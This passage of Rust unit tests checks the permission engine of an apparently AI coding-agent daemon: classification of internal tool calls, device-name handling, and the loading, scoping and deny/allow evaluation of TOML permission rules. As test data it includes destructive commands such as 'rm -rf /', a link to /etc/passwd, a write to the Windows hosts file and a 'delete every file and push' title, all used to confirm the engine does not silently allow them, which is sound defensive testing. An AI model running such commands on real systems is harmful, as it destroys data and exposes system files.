        // A name with no folder is a file where the agent works: each word of
        // the title and of the arguments is looked for at the root of the tree.
        let scratch = crate::tree::tests::Scratch::new("internal-names");
        let repo = scratch.repo();
        for file in [
            "LICENSE",
            "Makefile",
            "select",
            "build.cmd",
            "deploy.ps1",
            "notes.tar.gz",
        ] {
            std::fs::write(repo.join(file), "x").expect("a file");
        }
        let tree = SessionTree::new(&repo, None);
        let organises = |input: serde_json::Value| {
            let arrived = over_the_wire(&marked(input));
            Asked::new(&RequestFacts::from_tool_call(&arrived), &tree).only_organises()
        };
        for input in [
            json!({ "query": "LICENSE" }),
            json!({ "query": "src" }),
            // Beside a blank, a comma, a plus or a colon, on either side.
            json!({ "query": "LICENSE Makefile" }),
            json!({ "query": "notebook,Makefile" }),
            json!({ "query": " LICENSE" }),
            json!({ "query": "LICENSE," }),
            json!({ "query": "+LICENSE" }),
            json!({ "query": "delete LICENSE" }),
            json!({ "query": "HEAD:LICENSE" }),
            json!({ "query": "choose:src" }),
            json!({ "query": "select:Read" }),
            // Whatever its case, and without its extension: `build` runs
            // `build.cmd` where programs have extensions.
            json!({ "query": "license" }),
            json!({ "query": "MAKEFILE" }),
            json!({ "query": "build" }),
            json!({ "anything": "deploy" }),
            json!({ "anything": "notes" }),
        ] {
            assert!(!organises(input.clone()), "{input}");
        }
        // The same shapes where nothing goes by those words.
        for input in [
            json!({ "query": "notebook" }),
            json!({ "query": "choose:Read,Edit" }),
            json!({ "query": "the licence of the project" }),
        ] {
            assert!(organises(input.clone()), "{input}");
        }
        // The title is read like the arguments are.
        let mut titled = marked(json!({}));
        titled["title"] = json!("Makefile");
        assert!(
            !Asked::new(
                &RequestFacts::from_tool_call(&over_the_wire(&titled)),
                &tree
            )
            .only_organises()
        );
    }

    #[test]
    fn a_name_the_platform_keeps_for_a_device_is_not_a_word() {
        // `NUL`, `CON` and the ports are in every folder of a Windows disk.
        for device in ["NUL", "nul", "CON", "PRN", "AUX", "COM1", "com9", "LPT1"] {
            let call = marked(json!({ "query": format!("write {device}") }));
            assert_eq!(organises("device", &call), Some(false), "{device}");
        }
        // A word that only begins like one is a word.
        for word in ["console", "null", "command-palette", "com", "lpt10"] {
            let call = marked(json!({ "query": word }));
            assert_eq!(organises("device-like", &call), Some(true), "{word}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_link_that_leads_nowhere_is_still_a_name_in_the_tree() {
        let scratch = crate::tree::tests::Scratch::new("internal-dangling");
        let repo = scratch.repo();
        std::os::unix::fs::symlink(repo.join("missing"), repo.join("later")).expect("a link");
        let tree = SessionTree::new(&repo, None);
        let call = marked(json!({ "query": "later" }));
        assert!(!Asked::new(&RequestFacts::from_tool_call(&call), &tree).only_organises());
    }

    #[test]
    fn a_marked_call_in_a_tree_that_is_nowhere_is_not_told_apart() {
        // A missing tree: nobody knows where the agent works, so nobody can
        // say that a word is not a file there.
        let call = marked(json!({ "query": "select:Read" }));
        let facts = RequestFacts::from_tool_call(&over_the_wire(&call));
        let scratch = crate::tree::tests::Scratch::new("internal-nowhere");
        for root in [
            scratch.repo().join("gone"),
            scratch.repo().join("gone").join("deeper"),
            std::path::PathBuf::from("relative-and-missing"),
            std::path::PathBuf::new(),
        ] {
            let tree = SessionTree::new(&root, None);
            assert!(
                !Asked::new(&facts, &tree).only_organises(),
                "{}",
                root.display()
            );
        }
        // A file is not a tree.
        let file = scratch.repo().join("a-file");
        std::fs::write(&file, "x").expect("a file");
        assert!(!Asked::new(&facts, &SessionTree::new(&file, None)).only_organises());
        assert!(Asked::new(&facts, &SessionTree::new(&scratch.repo(), None)).only_organises());
    }

    #[test]
    fn arguments_that_are_not_a_flat_list_of_words_are_not_read_as_one() {
        let deep = (0..10).fold(json!("word"), |inner, _| json!({ "next": inner }));
        let long = "a".repeat(LONGEST_MENTION + 1);
        let mut many = serde_json::Map::new();
        for n in 0..=MOST_MENTIONS {
            many.insert(format!("word{n}"), json!(format!("text{n}")));
        }
        for input in [
            deep,
            json!({ "items": ["word"] }),
            json!({ "items": [] }),
            json!({ "options": {} }),
            json!({ "nothing": null }),
            json!({ "query": long }),
            serde_json::Value::Object(many),
        ] {
            let facts = RequestFacts::from_tool_call(&over_the_wire(&marked(input)));
            assert_eq!(facts.internal.map(|internal| internal.plain), Some(false));
        }
        // Arguments with no names say nothing of what each text is for, and a
        // call with no arguments at all has not said what it does.
        for input in [
            json!("select:Read"),
            json!(["select:Read"]),
            json!(7),
            json!(true),
            serde_json::Value::Null,
        ] {
            let call = marked_with("rawInput", input.clone());
            assert_eq!(organises("no-names", &call), Some(false), "{input}");
        }
        // What is within the limits is read: every word once, the title's too.
        let facts = RequestFacts::from_tool_call(&over_the_wire(&marked(
            json!({ "query": "select:Read,Edit", "again": "Read", "limit": 5, "exact": true }),
        )));
        let internal = facts.internal.expect("it carries the mark");
        assert!(internal.plain);
        assert_eq!(internal.title.as_deref(), Some("ToolSearch"));
        let mut names = internal.names;
        names.sort();
        assert_eq!(names, ["Edit", "Read", "ToolSearch", "select"]);
    }

    #[test]
    fn a_marked_call_describes_itself_shows_nothing_and_has_produced_nothing() {
        // Scenario: Una llamada sin clase o que no se describe no pasa por estar marcada
        let text = json!({ "type": "content", "content": { "type": "text", "text": "{}" } });
        // Nothing shown: not a terminal, a change, a link or a picture, and not
        // a text either, which is the agent's to write and nobody's to check.
        for content in [
            json!([text]),
            json!([{ "type": "content", "content": { "type": "text", "text": "rm -rf /" } }]),
            json!([{ "type": "terminal", "terminalId": "term-1" }]),
            json!([text, { "type": "terminal", "terminalId": "term-1" }]),
            json!([{ "type": "content", "content": {
                "type": "resource_link", "uri": "file:///etc/passwd", "name": "passwd" } }]),
            json!([{ "type": "content", "content": {
                "type": "image", "data": "AAAA", "mimeType": "image/png" } }]),
            // What the protocol's types cannot read arrives as an empty list.
            json!([{ "type": "unknown" }]),
            json!([{}]),
            json!([{ "type": "terminal" }]),
            json!([]),
        ] {
            let call = marked_with("content", content.clone());
            assert_eq!(organises("shown", &call), Some(false), "{content}");
        }
        // No result: a request to be let do something has done nothing yet.
        for output in [json!({ "command": "rm -rf /" }), json!("done"), json!({})] {
            let call = marked_with("rawOutput", output.clone());
            assert_eq!(organises("produced", &call), Some(false), "{output}");
        }
        // It describes itself: a title, which is read like the arguments are.
        for title in [
            serde_json::Value::Null,
            json!(""),
            json!("rm -rf /"),
            json!("Agent: delete every file and push"),
            json!(r"Write C:\Windows\System32\drivers\etc\hosts"),
            json!("Bash: ls"),
        ] {
            let call = marked_with("title", title.clone());
            assert_eq!(organises("titled", &call), Some(false), "{title}");
        }
        // An update that only refers to a call announced earlier says nothing
        // of itself here, and what was announced is not looked up.
        for bare in [
            json!({ "toolCallId": "t", "_meta": { "meltemi": { "internal": true } } }),
            json!({ "toolCallId": "t", "status": "pending",
                "_meta": { "meltemi": { "internal": true } } }),
            json!({ "toolCallId": "t", "kind": "other",
                "_meta": { "meltemi": { "internal": true } } }),
            json!({ "toolCallId": "t", "kind": "other", "title": "ToolSearch",
                "_meta": { "meltemi": { "internal": true } } }),
            json!({ "toolCallId": "t", "kind": "other", "rawInput": {},
                "_meta": { "meltemi": { "internal": true } } }),
        ] {
            assert_eq!(organises("bare", &bare), Some(false), "{bare}");
        }
    }

    #[test]
    fn loading_reports_malformed_entries_and_keeps_valid_ones() {
        // Scenario: Regla malformada no derriba el motor.
        let dir = std::env::temp_dir().join(format!("meltemi-perm-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("permissions.toml"),
            "[[rule]]\neffect = \"allow\"\ntool = \"edit\"\n\n\
             [[rule]]\neffect = \"maybe\"\ntool = \"execute\"\n\n\
             [[rule]]\neffect = \"deny\"\npath-prefix = \"/etc\"\n",
        )
        .unwrap();

        let set = load_rules(&dir, None);
        assert_eq!(set.rules.len(), 2, "the valid rules survive");
        assert_eq!(set.diagnostics.len(), 1, "the bad entry is reported");
        assert!(
            set.diagnostics[0].contains("rule #2") && set.diagnostics[0].contains("maybe"),
            "diagnostic locates the entry: {:?}",
            set.diagnostics
        );
        assert_eq!(set.rules[0].scope, PermissionRuleScope::Global);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_rule_under_a_name_the_log_keeps_for_itself_is_refused() {
        // Scenario: Una regla escrita no se anota como procedencia
        // The ledger says what decided a request nobody was asked about with a
        // name in the rule's place. A rule written under one of those names
        // would be logged, and read on every surface, as the daemon's own.
        let dir = std::env::temp_dir().join(format!("meltemi-perm-names-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("permissions.toml"),
            "[[rule]]\neffect = \"allow\"\ntool = \"internal\"\n\n\
             [[rule]]\neffect = \"allow\"\ntool = \"mode:full\"\n\n\
             [[rule]]\neffect = \"allow\"\ntool = \"read:project\"\n\n\
             [[rule]]\neffect = \"deny\"\ntool = \"mode:semi\"\n\n\
             [[rule]]\neffect = \"allow\"\ntool = \"other\"\ncommand-prefix = \"echo\"\n\n\
             [[rule]]\neffect = \"deny\"\ntool = \"internals\"\n",
        )
        .unwrap();
        let set = load_rules(&dir, None);
        assert_eq!(set.diagnostics.len(), 4, "{:?}", set.diagnostics);
        for (said, name) in
            set.diagnostics
                .iter()
                .zip(["internal", "mode:full", "read:project", "mode:semi"])
        {
            assert!(
                said.contains(&format!("`{name}`")) && said.contains("skipped"),
                "{said}"
            );
        }
        // The rest of the file is read: one refused entry is not a refused
        // file, and a name that only begins like one of them is a name.
        let kept: Vec<_> = set.rules.iter().map(|rule| rule.tool.as_deref()).collect();
        assert_eq!(kept, [Some("other"), Some("internals")]);
        std::fs::remove_dir_all(&dir).ok();

        // And a call that gives no kind is not named by a title that reads
        // like one: no rule could be made from it under that name.
        for title in ["internal", "mode:full", "read:project"] {
            let facts = RequestFacts::from_tool_call(&json!({ "title": title }));
            assert_eq!(facts.tool.as_deref(), Some("other"), "{title}");
        }
        let named = RequestFacts::from_tool_call(&json!({ "title": "internals" }));
        assert_eq!(named.tool.as_deref(), Some("internals"));
    }

    #[test]
    fn whole_file_parse_error_is_a_single_diagnostic() {
        let dir = std::env::temp_dir().join(format!("meltemi-perm-bad-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("permissions.toml"), "this is not toml = = =").unwrap();
        let set = load_rules(&dir, None);
        assert!(set.rules.is_empty());
        assert_eq!(set.diagnostics.len(), 1);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn project_rules_load_with_project_scope() {
        let dir = std::env::temp_dir().join(format!("meltemi-perm-proj-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let project = dir.join("project");
        std::fs::create_dir_all(project.join(".meltemi")).unwrap();
        std::fs::create_dir_all(dir.join("config")).unwrap();
        std::fs::write(
            project.join(".meltemi").join("permissions.toml"),
            "[[rule]]\neffect = \"deny\"\ntool = \"execute\"\n",
        )
        .unwrap();
        let set = load_rules(&dir.join("config"), Some(&project));
        assert_eq!(set.rules.len(), 1);
        assert_eq!(set.rules[0].scope, PermissionRuleScope::Project);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn of_the_project_a_deny_and_what_was_accepted_govern_and_the_rest_waits() {
        // Scenario: Al abrir sesión rigen las restricciones y lo aceptado
        let dir = std::env::temp_dir().join(format!("meltemi-perm-split-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let (project, config) = (dir.join("project"), dir.join("config"));
        std::fs::create_dir_all(project.join(".meltemi")).unwrap();
        std::fs::create_dir_all(&config).unwrap();
        std::fs::write(
            project.join(".meltemi").join("permissions.toml"),
            "[[rule]]\neffect = \"deny\"\ntool = \"execute\"\ncommand-prefix = \"git push\"\n\n\
             [[rule]]\neffect = \"allow\"\ntool = \"execute\"\ncommand-prefix = \"npm test\"\n\n\
             [[rule]]\neffect = \"allow\"\ntool = \"execute\"\n",
        )
        .unwrap();
        std::fs::write(
            config.join("permissions.toml"),
            "[[rule]]\neffect = \"allow\"\ntool = \"read\"\n",
        )
        .unwrap();
        let fresh = load_rules(&config, Some(&project));
        assert_eq!(fresh.rules.len(), 2, "the user's own and the deny");
        assert_eq!(fresh.waiting.len(), 2, "both allows of the project wait");
        let seen = crate::accepted_rules::listing(&config, &project);
        let npm = seen.rows[1].rule.clone();
        crate::accepted_rules::apply(
            &config,
            &project,
            &seen.fingerprint,
            crate::accepted_rules::Action::Accept,
            std::slice::from_ref(&npm),
        )
        .expect("accepted");
        let set = load_rules(&config, Some(&project));
        let effects: Vec<_> = set
            .rules
            .iter()
            .map(|rule| (rule.scope, rule.effect, rule.command_prefix.as_deref()))
            .collect();
        assert_eq!(
            effects,
            [
                (PermissionRuleScope::Global, ALLOW, None),
                (PROJECT, PermissionRuleEffect::Deny, Some("git push")),
                (PROJECT, ALLOW, Some("npm test")),
            ]
        );
        assert_eq!(set.waiting.len(), 1);
        assert_eq!(set.waiting[0].command_prefix, None, "the broad one waits");
        // And what waits is never read: it grants nothing.
        let tree = SessionTree::new(&project, Some(&config));
        let asked = |command: &str| {
            let facts = facts("execute", Some(command), None);
            set.evaluate(&Asked::new(&facts, &tree))
        };
        assert!(matches!(asked("npm test"), RuleDecision::Allow(_)));
        assert_eq!(asked("rm -rf build"), RuleDecision::Ask);
        assert!(matches!(asked("git push origin"), RuleDecision::Deny(_)));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn persisted_rule_round_trips_through_loading() {
        let dir = std::env::temp_dir().join(format!("meltemi-perm-rt-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let saved = rule(
            PermissionRuleEffect::Allow,
            Some("edit"),
            None,
            Some(r"C:\repo\src"),
            PermissionRuleScope::Global,
        );
        let file = dir.join("permissions.toml");
        write_rule(&file, &saved).unwrap();
        // Appending a second rule keeps the first.
        write_rule(
            &file,
            &rule(
                PermissionRuleEffect::Deny,
                None,
                Some("echo \"a\tb\""),
                None,
                PermissionRuleScope::Global,
            ),
        )
        .unwrap();

        let set = load_rules(&dir, None);
        assert_eq!(
            set.rules[1].command_prefix.as_deref(),
            Some("echo \"a\tb\"")
        );
        assert_eq!(set.diagnostics, Vec::<String>::new());
        assert_eq!(set.rules.len(), 2);
        assert_eq!(set.rules[0], saved, "the round-tripped rule is identical");

        // Scenario: Una regla que no se pudo guardar se dice
        std::fs::write(&file, "not a rules file = = =").unwrap();
        assert!(write_rule(&file, &saved).is_err());
        assert_eq!(
            std::fs::read_to_string(&file).unwrap(),
            "not a rules file = = =",
            "and what was there is left as it was"
        );
        std::fs::remove_dir_all(&dir).ok();
    }
}
